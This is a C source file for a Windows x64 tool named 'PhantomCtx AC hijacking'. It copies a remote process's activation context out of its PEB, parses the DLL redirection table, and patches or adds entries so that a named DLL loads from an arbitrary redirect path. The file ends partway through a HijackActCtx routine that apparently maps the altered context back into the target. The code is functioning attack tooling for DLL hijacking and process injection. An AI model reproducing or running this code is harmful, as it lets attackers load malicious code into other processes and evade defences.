#include <Windows.h>
#include <winternl.h>
#include <stdio.h>
#include <stdlib.h>
#include <wchar.h>

#include "actctx.h"
#include "ntdefs.h"

#if !defined(_M_X64)
#error "PhantomCtx AC hijacking currently supports native x64 builds only."
#endif

#define PEB_ACTIVATION_CONTEXT_DATA_OFFSET_X64 0x2F8u
#define ACTX_MAX_ENTRIES 65536u
#define ACTX_MAX_SEGMENTS 65536u

typedef struct _ACTX_VIEW {
    BYTE* blob;
    ULONG totalSize;
    ACTIVATION_CONTEXT_DATA* actx;
    ACTIVATION_CONTEXT_DATA_TOC_HEADER* toc;
    ACTIVATION_CONTEXT_DATA_TOC_ENTRY* dllToc;
    ACTIVATION_CONTEXT_STRING_SECTION_HEADER* section;
} ACTX_VIEW;

static BOOL range_ok(ULONG total, ULONG offset, ULONG size)
{
    return offset <= total && size <= total - offset;
}

static BOOL range_ok_size(ULONG total, ULONG offset, SIZE_T size)
{
    return size <= MAXDWORD && range_ok(total, offset, (ULONG)size);
}

static BOOL aligned4(ULONG value)
{
    return (value & 3u) == 0;
}

static BOOL multiply_ulong(ULONG count, SIZE_T elementSize, ULONG* result)
{
    SIZE_T bytes = 0;
    if (elementSize != 0 && count > (SIZE_T)-1 / elementSize) return FALSE;
    bytes = (SIZE_T)count * elementSize;
    if (bytes > MAXDWORD) return FALSE;
    *result = (ULONG)bytes;
    return TRUE;
}

static BOOL add_ulong(ULONG a, ULONG b, ULONG* result)
{
    if (a > MAXDWORD - b) return FALSE;
    *result = a + b;
    return TRUE;
}

static ULONG align4(ULONG value)
{
    return (value + 3u) & ~3u;
}

static BOOL wide_byte_length(const WCHAR* text, ULONG* byteLength)
{
    if (!text || !byteLength) return FALSE;
    SIZE_T chars = wcslen(text);
    if (chars > (MAXDWORD / sizeof(WCHAR))) return FALSE;
    *byteLength = (ULONG)(chars * sizeof(WCHAR));
    return TRUE;
}

static void print_wcs(const WCHAR* text, ULONG byteLength)
{
    if (!text) return;
    ULONG chars = byteLength / sizeof(WCHAR);
    for (ULONG i = 0; i < chars; i++) wprintf(L"%c", text[i]);
}

static BOOL get_actx_view(const BYTE* blob, ULONG totalSize, ACTX_VIEW* view)
{
    if (!blob || !view || totalSize < sizeof(ACTIVATION_CONTEXT_DATA) ||
        totalSize > ACTCTX_MAX_BLOB_SIZE)
        return FALSE;

    ZeroMemory(view, sizeof(*view));
    view->blob = (BYTE*)blob;
    view->totalSize = totalSize;
    view->actx = (ACTIVATION_CONTEXT_DATA*)blob;

    if (view->actx->Magic != ACTX_MAGIC ||
        view->actx->HeaderSize < sizeof(ACTIVATION_CONTEXT_DATA) ||
        view->actx->HeaderSize > totalSize ||
        view->actx->TotalSize != totalSize)
        return FALSE;

    if (view->actx->DefaultTocOffset == 0 ||
        !aligned4(view->actx->DefaultTocOffset) ||
        !range_ok(totalSize, view->actx->DefaultTocOffset,
                  sizeof(ACTIVATION_CONTEXT_DATA_TOC_HEADER)))
        return FALSE;

    view->toc = (ACTIVATION_CONTEXT_DATA_TOC_HEADER*)
        (blob + view->actx->DefaultTocOffset);
    if (view->toc->HeaderSize < sizeof(ACTIVATION_CONTEXT_DATA_TOC_HEADER) ||
        view->toc->EntryCount > ACTX_MAX_ENTRIES ||
        !aligned4(view->toc->FirstEntryOffset))
        return FALSE;

    ULONG tocBytes = 0;
    if (!multiply_ulong(view->toc->EntryCount,
                        sizeof(ACTIVATION_CONTEXT_DATA_TOC_ENTRY), &tocBytes) ||
        !range_ok(totalSize, view->toc->FirstEntryOffset, tocBytes))
        return FALSE;

    ACTIVATION_CONTEXT_DATA_TOC_ENTRY* entries =
        (ACTIVATION_CONTEXT_DATA_TOC_ENTRY*)
            (blob + view->toc->FirstEntryOffset);

    for (ULONG i = 0; i < view->toc->EntryCount; i++) {
        if (!aligned4(entries[i].Offset)) {
            if (entries[i].Id == ACTIVATION_CONTEXT_SECTION_DLL_REDIRECTION)
                return FALSE;
            continue;
        }
        if (entries[i].Length != 0 &&
            !range_ok(totalSize, entries[i].Offset, entries[i].Length))
            return FALSE;
        if (entries[i].Id == ACTIVATION_CONTEXT_SECTION_DLL_REDIRECTION)
            view->dllToc = &entries[i];
    }

    if (!view->dllToc) return TRUE;

    if (view->dllToc->Format != ACTIVATION_CONTEXT_SECTION_FORMAT_STRING_TABLE ||
        !range_ok(totalSize, view->dllToc->Offset,
                  sizeof(ACTIVATION_CONTEXT_STRING_SECTION_HEADER)))
        return FALSE;

    view->section = (ACTIVATION_CONTEXT_STRING_SECTION_HEADER*)
        (blob + view->dllToc->Offset);
    if (view->section->Magic != STRING_SECTION_MAGIC ||
        view->section->HeaderSize < sizeof(ACTIVATION_CONTEXT_STRING_SECTION_HEADER) ||
        view->section->ElementCount > ACTX_MAX_ENTRIES ||
        !aligned4(view->section->ElementListOffset))
        return FALSE;

    ULONG elementBytes = 0;
    ULONG b1Offset = view->dllToc->Offset;
    if (b1Offset > totalSize ||
        !multiply_ulong(view->section->ElementCount,
                        sizeof(ACTIVATION_CONTEXT_STRING_SECTION_ENTRY), &elementBytes) ||
        !range_ok(totalSize - b1Offset,
                  view->section->ElementListOffset, elementBytes))
        return FALSE;

    return TRUE;
}

BOOL ActCtxValidate(const BYTE* blob, ULONG totalSize)
{
    ACTX_VIEW view;
    return get_actx_view(blob, totalSize, &view);
}

BOOL ActCtxHasDllRedirection(const BYTE* blob, ULONG totalSize)
{
    ACTX_VIEW view;
    return get_actx_view(blob, totalSize, &view) && view.dllToc != NULL;
}

static BOOL validate_redir_entry(
    const ACTX_VIEW* view,
    ULONG entryIndex,
    ACTIVATION_CONTEXT_STRING_SECTION_ENTRY** stringEntry,
    ACTIVATION_CONTEXT_DATA_DLL_REDIRECTION** redirection
)
{
    if (!view || !view->dllToc || !view->section || !stringEntry || !redirection)
        return FALSE;
    if (entryIndex >= view->section->ElementCount)
        return FALSE;

    ULONG b1Offset = view->dllToc->Offset;
    ULONG entriesOffset = view->section->ElementListOffset;
    ULONG entriesBytes = 0;
    if (!multiply_ulong(view->section->ElementCount,
                        sizeof(ACTIVATION_CONTEXT_STRING_SECTION_ENTRY), &entriesBytes) ||
        !range_ok(view->totalSize - b1Offset, entriesOffset, entriesBytes))
        return FALSE;

    ACTIVATION_CONTEXT_STRING_SECTION_ENTRY* entries =
        (ACTIVATION_CONTEXT_STRING_SECTION_ENTRY*)
            (view->blob + b1Offset + entriesOffset);
    ACTIVATION_CONTEXT_STRING_SECTION_ENTRY* entry = &entries[entryIndex];

    if (!aligned4(entry->Offset) || entry->Length < sizeof(ACTIVATION_CONTEXT_DATA_DLL_REDIRECTION) ||
        !range_ok(view->totalSize - b1Offset, entry->Offset,
                  sizeof(ACTIVATION_CONTEXT_DATA_DLL_REDIRECTION)))
        return FALSE;

    ACTIVATION_CONTEXT_DATA_DLL_REDIRECTION* redir =
        (ACTIVATION_CONTEXT_DATA_DLL_REDIRECTION*)
            (view->blob + b1Offset + entry->Offset);
    if (redir->Size < sizeof(ACTIVATION_CONTEXT_DATA_DLL_REDIRECTION))
        return FALSE;

    *stringEntry = entry;
    *redirection = redir;
    return TRUE;
}

static BOOL find_dll_entry(
    const ACTX_VIEW* view,
    const WCHAR* dllName,
    ULONG* entryIndex
)
{
    if (!view || !view->section || !dllName || !entryIndex) return FALSE;
    ULONG keyBytes = 0;
    if (!wide_byte_length(dllName, &keyBytes) || keyBytes == 0) return FALSE;

    ULONG b1Offset = view->dllToc->Offset;
    ULONG entriesBytes = 0;
    if (!multiply_ulong(view->section->ElementCount,
                        sizeof(ACTIVATION_CONTEXT_STRING_SECTION_ENTRY), &entriesBytes) ||
        !range_ok(view->totalSize - b1Offset,
                  view->section->ElementListOffset, entriesBytes))
        return FALSE;

    ACTIVATION_CONTEXT_STRING_SECTION_ENTRY* entries =
        (ACTIVATION_CONTEXT_STRING_SECTION_ENTRY*)
            (view->blob + b1Offset + view->section->ElementListOffset);

    for (ULONG i = 0; i < view->section->ElementCount; i++) {
        if (entries[i].KeyLength != keyBytes ||
            !range_ok(view->totalSize - b1Offset,
                      entries[i].KeyOffset, entries[i].KeyLength))
            continue;

        const WCHAR* existing = (const WCHAR*)
            (view->blob + b1Offset + entries[i].KeyOffset);
        BOOL match = TRUE;
        for (ULONG c = 0; c < keyBytes / sizeof(WCHAR); c++) {
            WCHAR left = existing[c];
            WCHAR right = dllName[c];
            if (left >= L'A' && left <= L'Z') left += (L'a' - L'A');
            if (right >= L'A' && right <= L'Z') right += (L'a' - L'A');
            if (left != right) {
                match = FALSE;
                break;
            }
        }
        if (match) {
            *entryIndex = i;
            return TRUE;
        }
    }
    return FALSE;
}

static WCHAR* assemble_path(
    const ACTX_VIEW* view,
    const ACTIVATION_CONTEXT_DATA_DLL_REDIRECTION* redir
)
{
    if (!view || !redir || redir->PathSegmentCount == 0 ||
        redir->PathSegmentCount > ACTX_MAX_SEGMENTS ||
        redir->TotalPathLength == 0 || (redir->TotalPathLength & 1u) != 0 ||
        !aligned4(redir->PathSegmentOffset))
        return NULL;

    ULONG b1Offset = view->dllToc->Offset;
    ULONG segmentBytes = 0;
    if (!multiply_ulong(redir->PathSegmentCount,
                        sizeof(ACTIVATION_CONTEXT_DATA_DLL_REDIRECTION_PATH_SEGMENT),
                        &segmentBytes) ||
        redir->PathSegmentOffset > view->totalSize - b1Offset ||
        !range_ok(view->totalSize - b1Offset,
                  redir->PathSegmentOffset, segmentBytes))
        return NULL;

    ULONG resultBytes = 0;
    if (!add_ulong(redir->TotalPathLength, sizeof(WCHAR), &resultBytes))
        return NULL;
    WCHAR* result = (WCHAR*)malloc(resultBytes);
    if (!result) return NULL;
    ZeroMemory(result, resultBytes);

    const ACTIVATION_CONTEXT_DATA_DLL_REDIRECTION_PATH_SEGMENT* segments =
        (const ACTIVATION_CONTEXT_DATA_DLL_REDIRECTION_PATH_SEGMENT*)
            (view->blob + b1Offset + redir->PathSegmentOffset);
    BYTE* cursor = (BYTE*)result;
    ULONG remaining = redir->TotalPathLength;

    for (ULONG i = 0; i < redir->PathSegmentCount; i++) {
        if (segments[i].Length == 0 || (segments[i].Length & 1u) != 0 ||
            segments[i].Length > remaining ||
            segments[i].Offset > view->totalSize - b1Offset ||
            !range_ok(view->totalSize - b1Offset,
                      segments[i].Offset, segments[i].Length)) {
            free(result);
            return NULL;
        }
        memcpy(cursor, view->blob + b1Offset + segments[i].Offset, segments[i].Length);
        cursor += segments[i].Length;
        remaining -= segments[i].Length;
    }

    if (remaining != 0) {
        free(result);
        return NULL;
    }
    return result;
}

static ULONG x65599_hash(const WCHAR* text, ULONG byteLength)
{
    ULONG hash = 0;
    for (ULONG i = 0; i < byteLength / sizeof(WCHAR); i++) {
        WCHAR c = text[i];
        if (c >= L'a' && c <= L'z') c -= (L'a' - L'A');
        hash = hash * 65599u + c;
    }
    return hash;
}

BOOL ActCtxGetRosterCount(const BYTE* blob, ULONG totalSize, ULONG* rosterCount)
{
    ACTX_VIEW view;
    if (!rosterCount || !get_actx_view(blob, totalSize, &view)) return FALSE;
    *rosterCount = 0;

    ULONG offset = view.actx->AssemblyRosterOffset;
    if (offset == 0 || !aligned4(offset) ||
        !range_ok(totalSize, offset,
                  sizeof(ACTIVATION_CONTEXT_DATA_ASSEMBLY_ROSTER_HEADER)))
        return FALSE;

    const ACTIVATION_CONTEXT_DATA_ASSEMBLY_ROSTER_HEADER* roster =
        (const ACTIVATION_CONTEXT_DATA_ASSEMBLY_ROSTER_HEADER*)(blob + offset);
    if (roster->HeaderSize < sizeof(*roster) ||
        roster->AssemblyCount > ACTX_MAX_ENTRIES)
        return FALSE;

    *rosterCount = roster->AssemblyCount;
    return TRUE;
}

BOOL ActCtxValidateRosterIndex(const BYTE* blob, ULONG totalSize, ULONG rosterIndex)
{
    ULONG count = 0;
    return ActCtxGetRosterCount(blob, totalSize, &count) &&
           rosterIndex >= 1 && rosterIndex <= count;
}

BOOL ActCtxContainsDllEntry(const BYTE* blob, ULONG totalSize, const WCHAR* dllName)
{
    ACTX_VIEW view;
    ULONG entryIndex = 0;
    return get_actx_view(blob, totalSize, &view) && view.section &&
           find_dll_entry(&view, dllName, &entryIndex);
}

static BOOL choose_roster_index(const ACTX_VIEW* view, ULONG* rosterIndex)
{
    if (!view || !view->section || !rosterIndex) return FALSE;
    ULONG count = 0;
    if (!ActCtxGetRosterCount(view->blob, view->totalSize, &count) || count == 0)
        return FALSE;

    for (ULONG i = 0; i < view->section->ElementCount; i++) {
        ACTIVATION_CONTEXT_STRING_SECTION_ENTRY* entry = NULL;
        ACTIVATION_CONTEXT_DATA_DLL_REDIRECTION* redir = NULL;
        if (!validate_redir_entry(view, i, &entry, &redir)) continue;
        if (entry->AssemblyRosterIndex >= 1 && entry->AssemblyRosterIndex <= count) {
            *rosterIndex = entry->AssemblyRosterIndex;
            return TRUE;
        }
    }

    *rosterIndex = 1;
    return TRUE;
}

void* CopyRemoteActCtxByHandle(
    fnNtQueryInformationProcess pNtQueryInformationProcess,
    fnNtReadVirtualMemory pNtReadVirtualMemory,
    HANDLE hProcess,
    PSIZE_T actCtxSize)
{
    if (!pNtQueryInformationProcess || !pNtReadVirtualMemory || !hProcess || !actCtxSize)
        return NULL;
    *actCtxSize = 0;

    PROCESS_BASIC_INFORMATION pbi = { 0 };
    ULONG returnLength = 0;
    NTSTATUS status = pNtQueryInformationProcess(
        hProcess, ProcessBasicInformation, &pbi, sizeof(pbi), &returnLength);
    if (!NT_SUCCESS(status) || !pbi.PebBaseAddress) {
        printf("[ERROR] NtQueryInformationProcess failed: 0x%08lX\n", (unsigned long)status);
        return NULL;
    }

    PVOID actxBase = NULL;
    SIZE_T got = 0;
    status = pNtReadVirtualMemory(
        hProcess,
        (PVOID)((ULONG_PTR)pbi.PebBaseAddress + PEB_ACTIVATION_CONTEXT_DATA_OFFSET_X64),
        &actxBase, sizeof(actxBase), &got);
    if (!NT_SUCCESS(status) || got != sizeof(actxBase) || !actxBase) {
        printf("[ERROR] Reading PEB.ActivationContextData failed: 0x%08lX\n",
               (unsigned long)status);
        return NULL;
    }

    ACTIVATION_CONTEXT_DATA header = { 0 };
    status = pNtReadVirtualMemory(hProcess, actxBase, &header, sizeof(header), &got);
    if (!NT_SUCCESS(status) || got != sizeof(header)) {
        printf("[ERROR] Reading ACTIVATION_CONTEXT_DATA header failed: 0x%08lX\n",
               (unsigned long)status);
        return NULL;
    }
    if (header.Magic != ACTX_MAGIC ||
        header.TotalSize < sizeof(ACTIVATION_CONTEXT_DATA) ||
        header.TotalSize > ACTCTX_MAX_BLOB_SIZE) {
        printf("[ERROR] Invalid Activation Context header (Magic=0x%08lX TotalSize=0x%lX).\n",
               header.Magic, header.TotalSize);
        return NULL;
    }

    SIZE_T blobSize = (SIZE_T)header.TotalSize;
    BYTE* blob = (BYTE*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, blobSize);
    if (!blob) {
        printf("[ERROR] HeapAlloc(%zu) failed.\n", blobSize);
        return NULL;
    }

    status = pNtReadVirtualMemory(hProcess, actxBase, blob, blobSize, &got);
    if (!NT_SUCCESS(status) || got != blobSize || !ActCtxValidate(blob, header.TotalSize)) {
        printf("[ERROR] Activation Context copy or validation failed: 0x%08lX (%zu/%zu bytes).\n",
               (unsigned long)status, got, blobSize);
        HeapFree(GetProcessHeap(), 0, blob);
        return NULL;
    }

    *actCtxSize = blobSize;
    printf("[SUCCESS] Activation Context copied and validated (%zu bytes).\n", blobSize);
    return blob;
}

void ParseDllRedirections(const BYTE* blob, ULONG totalSize)
{
    ACTX_VIEW view;
    if (!get_actx_view(blob, totalSize, &view)) {
        wprintf(L"[ERROR] ACTIVATION_CONTEXT_DATA failed structural validation.\n");
        return;
    }

    wprintf(L"\n+-[ ACTIVATION CONTEXT DATA ]\n");
    wprintf(L"|  Magic         : 0x%08lX\n", view.actx->Magic);
    wprintf(L"|  FormatVersion : %lu\n", view.actx->FormatVersion);
    wprintf(L"|  TotalSize     : 0x%lX (%lu bytes)\n", view.actx->TotalSize, view.actx->TotalSize);
    wprintf(L"|  Flags         : 0x%08lX\n", view.actx->Flags);

    ULONG rosterCount = 0;
    if (ActCtxGetRosterCount(blob, totalSize, &rosterCount))
        wprintf(L"|  RosterCount   : %lu\n", rosterCount);
    else
        wprintf(L"|  RosterCount   : <invalid>\n");

    wprintf(L"+--[ TOC ] %lu entries\n", view.toc->EntryCount);
    ACTIVATION_CONTEXT_DATA_TOC_ENTRY* entries =
        (ACTIVATION_CONTEXT_DATA_TOC_ENTRY*)
            (blob + view.toc->FirstEntryOffset);
    for (ULONG i = 0; i < view.toc->EntryCount; i++) {
        wprintf(L"|  [%02lu] Id=%-2lu Format=%lu Offset=0x%04lX Length=0x%04lX%s\n",
                i, entries[i].Id, entries[i].Format, entries[i].Offset, entries[i].Length,
                entries[i].Id == ACTIVATION_CONTEXT_SECTION_DLL_REDIRECTION
                    ? L"  <-- DLL Redirection" : L"");
    }

    if (!view.dllToc) {
        wprintf(L"+--[ DLL REDIRECTION ] not present\n\n");
        return;
    }

    ULONG b1Offset = view.dllToc->Offset;
    wprintf(L"+--[ DLL REDIRECTION ] %lu entries\n", view.section->ElementCount);

    for (ULONG i = 0; i < view.section->ElementCount; i++) {
        ACTIVATION_CONTEXT_STRING_SECTION_ENTRY* entry = NULL;
        ACTIVATION_CONTEXT_DATA_DLL_REDIRECTION* redir = NULL;
        if (!validate_redir_entry(&view, i, &entry, &redir)) {
            wprintf(L"|  [%02lu] <malformed entry>\n", i);
            continue;
        }

        wprintf(L"|  [%02lu] ", i);
        if (range_ok(view.totalSize - b1Offset, entry->KeyOffset, entry->KeyLength)) {
            const WCHAR* key = (const WCHAR*)(blob + b1Offset + entry->KeyOffset);
            print_wcs(key, entry->KeyLength);
        } else {
            wprintf(L"<key out of range>");
        }
        wprintf(L"\n");
        wprintf(L"|       PseudoKey  : 0x%08lX\n", entry->PseudoKey);
        wprintf(L"|       RosterIdx  : %lu%s\n", entry->AssemblyRosterIndex,
                (rosterCount > 0 && entry->AssemblyRosterIndex >= 1 &&
                 entry->AssemblyRosterIndex <= rosterCount) ? L"" : L" <invalid>");
        wprintf(L"|       Flags      : 0x%08lX\n", redir->Flags);
        wprintf(L"|       Segments   : %lu  PathLen=%lu bytes\n",
                redir->PathSegmentCount, redir->TotalPathLength);

        WCHAR* fullPath = assemble_path(&view, redir);
        if (fullPath) {
            wprintf(L"|       Path       : %s\n", fullPath);
            free(fullPath);
        } else {
            wprintf(L"|       Path       : <invalid segment data>\n");
        }
    }
    wprintf(L"+--[ END ]\n\n");
}

BOOL PatchDllRedirectionEntry(
    BYTE** blob,
    ULONG* totalSize,
    ULONG entryIdx,
    const WCHAR* redirectPath)
{
    if (!blob || !*blob || !totalSize || !redirectPath) return FALSE;

    ACTX_VIEW view;
    if (!get_actx_view(*blob, *totalSize, &view) || !view.section) {
        fprintf(stderr, "[ERROR] AC patch: invalid blob or missing DLL redirection section.\n");
        return FALSE;
    }

    ACTIVATION_CONTEXT_STRING_SECTION_ENTRY* entry = NULL;
    ACTIVATION_CONTEXT_DATA_DLL_REDIRECTION* redir = NULL;
    if (!validate_redir_entry(&view, entryIdx, &entry, &redir)) {
        fprintf(stderr, "[ERROR] AC patch: entry %lu is out of range or malformed.\n", entryIdx);
        return FALSE;
    }

    ULONG pathBytes = 0;
    if (!wide_byte_length(redirectPath, &pathBytes)) {
        fprintf(stderr, "[ERROR] AC patch: redirect path is too long.\n");
        return FALSE;
    }

    ULONG oldTotalSize = *totalSize;
    ULONG segmentOffset = align4(*totalSize);
    ULONG stringOffset = 0;
    ULONG newTotalSize = 0;
    if (!add_ulong(segmentOffset,
                   sizeof(ACTIVATION_CONTEXT_DATA_DLL_REDIRECTION_PATH_SEGMENT),
                   &stringOffset) ||
        !add_ulong(stringOffset, pathBytes, &newTotalSize) ||
        newTotalSize > ACTCTX_MAX_BLOB_SIZE) {
        fprintf(stderr, "[ERROR] AC patch: expanded blob exceeds the size limit.\n");
        return FALSE;
    }

    BYTE* resized = (BYTE*)HeapReAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, *blob, newTotalSize);
    if (!resized) {
        fprintf(stderr, "[ERROR] AC patch: HeapReAlloc(%lu) failed.\n", newTotalSize);
        return FALSE;
    }
    *blob = resized;

    for (ULONG i = *totalSize; i < segmentOffset; i++) resized[i] = 0;
    if (!get_actx_view(resized, *totalSize, &view) ||
        !validate_redir_entry(&view, entryIdx, &entry, &redir)) {
        fprintf(stderr, "[ERROR] AC patch: blob became invalid after reallocation.\n");
        return FALSE;
    }

    ULONG b1Offset = view.dllToc->Offset;
    if (segmentOffset < b1Offset) {
        fprintf(stderr, "[ERROR] AC patch: invalid segment offset.\n");
        return FALSE;
    }

    ACTIVATION_CONTEXT_DATA_DLL_REDIRECTION_PATH_SEGMENT* segment =
        (ACTIVATION_CONTEXT_DATA_DLL_REDIRECTION_PATH_SEGMENT*)(resized + segmentOffset);
    WCHAR* pathDestination = (WCHAR*)(resized + stringOffset);
    memcpy(pathDestination, redirectPath, pathBytes);

    segment->Length = pathBytes;
    segment->Offset = stringOffset - b1Offset;

    ULONG oldFlags = redir->Flags;
    redir->PathSegmentCount = 1;
    redir->TotalPathLength = pathBytes;
    redir->PathSegmentOffset = segmentOffset - b1Offset;
    redir->Flags = oldFlags;

    view.actx->TotalSize = newTotalSize;
    view.dllToc->Length = newTotalSize - b1Offset;
    *totalSize = newTotalSize;

    if (!ActCtxValidate(resized, newTotalSize)) {
        fprintf(stderr, "[ERROR] AC patch: final blob validation failed.\n");
        return FALSE;
    }

    printf("[PATCH] entry[%lu] Flags preserved as 0x%08lX; TotalSize 0x%lX -> 0x%lX\n",
           entryIdx, redir->Flags, oldTotalSize, *totalSize);
    printf("[PATCH] Redirect path: %ls\n", redirectPath);
    return TRUE;
}

BOOL AddDllRedirectionEntry(
    BYTE** blob,
    ULONG* totalSize,
    const WCHAR* dllName,
    const WCHAR* redirectPath)
{
    if (!blob || !*blob || !totalSize || !dllName || !dllName[0] || !redirectPath)
        return FALSE;

    ACTX_VIEW view;
    if (!get_actx_view(*blob, *totalSize, &view) || !view.section) {
        fprintf(stderr, "[ERROR] AC add: invalid blob or missing DLL redirection section.\n");
        return FALSE;
    }

    ULONG existingIndex = 0;
    if (find_dll_entry(&view, dllName, &existingIndex)) {
        fprintf(stderr, "[ERROR] AC add: '%ls' already exists at entry %lu.\n",
                dllName, existingIndex);
        return FALSE;
    }

    ULONG keyBytes = 0;
    ULONG pathBytes = 0;
    if (!wide_byte_length(dllName, &keyBytes) || keyBytes == 0 ||
        !wide_byte_length(redirectPath, &pathBytes)) {
        fprintf(stderr, "[ERROR] AC add: DLL name or redirect path is too long.\n");
        return FALSE;
    }

    ULONG rosterIndex = 0;
    if (!choose_roster_index(&view, &rosterIndex) ||
        !ActCtxValidateRosterIndex(*blob, *totalSize, rosterIndex)) {
        fprintf(stderr, "[ERROR] AC add: no valid assembly roster index is available.\n");
        return FALSE;
    }

    ULONG b1Offset = view.dllToc->Offset;
    ULONG oldArrayOffset = 0;
    ULONG oldArrayBytes = 0;
    if (!add_ulong(b1Offset, view.section->ElementListOffset, &oldArrayOffset) ||
        !multiply_ulong(view.section->ElementCount,
                        sizeof(ACTIVATION_CONTEXT_STRING_SECTION_ENTRY), &oldArrayBytes) ||
        !range_ok(*totalSize, oldArrayOffset, oldArrayBytes)) {
        fprintf(stderr, "[ERROR] AC add: existing entry array is malformed.\n");
        return FALSE;
    }

    ULONG oldTotalSize = *totalSize;
    ULONG cursor = align4(oldTotalSize);
    ULONG relocatedArrayOffset = cursor;
    ULONG newEntryOffset = 0;
    ULONG keyOffset = 0;
    ULONG redirOffset = 0;
    ULONG segmentOffset = 0;
    ULONG stringOffset = 0;
    ULONG newTotalSize = 0;

    if (relocatedArrayOffset < b1Offset ||
        !add_ulong(cursor, oldArrayBytes, &cursor)) {
        fprintf(stderr, "[ERROR] AC add: entry array relocation overflow.\n");
        return FALSE;
    }

    newEntryOffset = cursor;
    if (!add_ulong(cursor, sizeof(ACTIVATION_CONTEXT_STRING_SECTION_ENTRY), &cursor)) {
        fprintf(stderr, "[ERROR] AC add: new entry overflow.\n");
        return FALSE;
    }

    keyOffset = cursor;
    if (!add_ulong(cursor, keyBytes, &cursor)) {
        fprintf(stderr, "[ERROR] AC add: DLL key overflow.\n");
        return FALSE;
    }

    if (cursor > MAXDWORD - 3u) {
        fprintf(stderr, "[ERROR] AC add: alignment overflow.\n");
        return FALSE;
    }
    cursor = align4(cursor);

    redirOffset = cursor;
    if (!add_ulong(cursor, sizeof(ACTIVATION_CONTEXT_DATA_DLL_REDIRECTION), &cursor)) {
        fprintf(stderr, "[ERROR] AC add: redirection structure overflow.\n");
        return FALSE;
    }

    segmentOffset = cursor;
    if (!add_ulong(cursor,
                   sizeof(ACTIVATION_CONTEXT_DATA_DLL_REDIRECTION_PATH_SEGMENT), &cursor)) {
        fprintf(stderr, "[ERROR] AC add: path segment overflow.\n");
        return FALSE;
    }

    stringOffset = cursor;
    if (!add_ulong(cursor, pathBytes, &newTotalSize) ||
        newTotalSize > ACTCTX_MAX_BLOB_SIZE) {
        fprintf(stderr, "[ERROR] AC add: expanded blob exceeds the size limit.\n");
        return FALSE;
    }

    BYTE* resized = (BYTE*)HeapReAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, *blob, newTotalSize);
    if (!resized) {
        fprintf(stderr, "[ERROR] AC add: HeapReAlloc(%lu) failed.\n", newTotalSize);
        return FALSE;
    }
    *blob = resized;

    for (ULONG i = oldTotalSize; i < relocatedArrayOffset; i++) resized[i] = 0;
    if (!get_actx_view(resized, oldTotalSize, &view) || !view.section) {
        fprintf(stderr, "[ERROR] AC add: blob became invalid after reallocation.\n");
        return FALSE;
    }
    b1Offset = view.dllToc->Offset;

    memmove(resized + relocatedArrayOffset,
            resized + b1Offset + view.section->ElementListOffset,
            oldArrayBytes);

    ACTIVATION_CONTEXT_STRING_SECTION_ENTRY* newEntry =
        (ACTIVATION_CONTEXT_STRING_SECTION_ENTRY*)(resized + newEntryOffset);
    memcpy(resized + keyOffset, dllName, keyBytes);

    ACTIVATION_CONTEXT_DATA_DLL_REDIRECTION* redir =
        (ACTIVATION_CONTEXT_DATA_DLL_REDIRECTION*)(resized + redirOffset);
    ACTIVATION_CONTEXT_DATA_DLL_REDIRECTION_PATH_SEGMENT* segment =
        (ACTIVATION_CONTEXT_DATA_DLL_REDIRECTION_PATH_SEGMENT*)(resized + segmentOffset);
    memcpy(resized + stringOffset, redirectPath, pathBytes);

    segment->Length = pathBytes;
    segment->Offset = stringOffset - b1Offset;
    redir->Size = sizeof(ACTIVATION_CONTEXT_DATA_DLL_REDIRECTION);
    redir->Flags = ACTX_DLL_REDIR_PATH_INCLUDES_BASE_NAME;
    redir->TotalPathLength = pathBytes;
    redir->PathSegmentCount = 1;
    redir->PathSegmentOffset = segmentOffset - b1Offset;

    newEntry->PseudoKey = x65599_hash(dllName, keyBytes);
    newEntry->KeyOffset = keyOffset - b1Offset;
    newEntry->KeyLength = keyBytes;
    newEntry->Offset = redirOffset - b1Offset;
    newEntry->Length = sizeof(ACTIVATION_CONTEXT_DATA_DLL_REDIRECTION) +
                       sizeof(ACTIVATION_CONTEXT_DATA_DLL_REDIRECTION_PATH_SEGMENT) +
                       pathBytes;
    newEntry->AssemblyRosterIndex = rosterIndex;

    view.section->ElementListOffset = relocatedArrayOffset - b1Offset;
    view.section->ElementCount += 1;
    view.section->SearchStructureOffset = 0;

    ACTIVATION_CONTEXT_STRING_SECTION_ENTRY* array =
        (ACTIVATION_CONTEXT_STRING_SECTION_ENTRY*)(resized + relocatedArrayOffset);
    for (ULONG i = 1; i < view.section->ElementCount; i++) {
        ACTIVATION_CONTEXT_STRING_SECTION_ENTRY value = array[i];
        LONG j = (LONG)i - 1;
        while (j >= 0 && array[j].PseudoKey > value.PseudoKey) {
            array[j + 1] = array[j];
            j--;
        }
        array[j + 1] = value;
    }

    view.actx->TotalSize = newTotalSize;
    view.dllToc->Length = newTotalSize - b1Offset;
    *totalSize = newTotalSize;

    if (!ActCtxValidate(resized, newTotalSize)) {
        fprintf(stderr, "[ERROR] AC add: final blob validation failed.\n");
        return FALSE;
    }

    printf("[ADD] DLL=%ls RosterIndex=%lu ElementCount=%lu TotalSize 0x%lX -> 0x%lX\n",
           dllName, rosterIndex, view.section->ElementCount, oldTotalSize, newTotalSize);
    return TRUE;
}

BOOL PatchOrAddDllRedirection(
    BYTE** blob,
    ULONG* totalSize,
    const WCHAR* dllName,
    const WCHAR* redirectPath)
{
    if (!blob || !*blob || !totalSize || !dllName || !redirectPath) return FALSE;

    ACTX_VIEW view;
    if (!get_actx_view(*blob, *totalSize, &view) || !view.section) {
        fprintf(stderr, "[ERROR] AC patch-or-add: missing DLL redirection section.\n");
        return FALSE;
    }

    ULONG entryIndex = 0;
    if (find_dll_entry(&view, dllName, &entryIndex)) {
        printf("[+] '%ls' found at entry[%lu]; patching existing redirection.\n",
               dllName, entryIndex);
        return PatchDllRedirectionEntry(blob, totalSize, entryIndex, redirectPath);
    }

    printf("[+] '%ls' not found; adding a new redirection entry.\n", dllName);
    return AddDllRedirectionEntry(blob, totalSize, dllName, redirectPath);
}

NTSTATUS HijackActCtx(
    fnNtReadVirtualMemory pNtReadVirtualMemory,
    fnNtCreateSection pNtCreateSection,
    fnNtMapViewOfSection pNtMapViewOfSection,
    fnNtUnmapViewOfSection pNtUnmapViewOfSection,
    fnNtQueryInformationProcess pNtQueryInformationProcess,
    HANDLE hProcess,
    void* actCtxBlob,
    SIZE_T actCtxSize,
    BOOL* commitStarted)
{
    if (!pNtReadVirtualMemory || !pNtCreateSection || !pNtMapViewOfSection ||
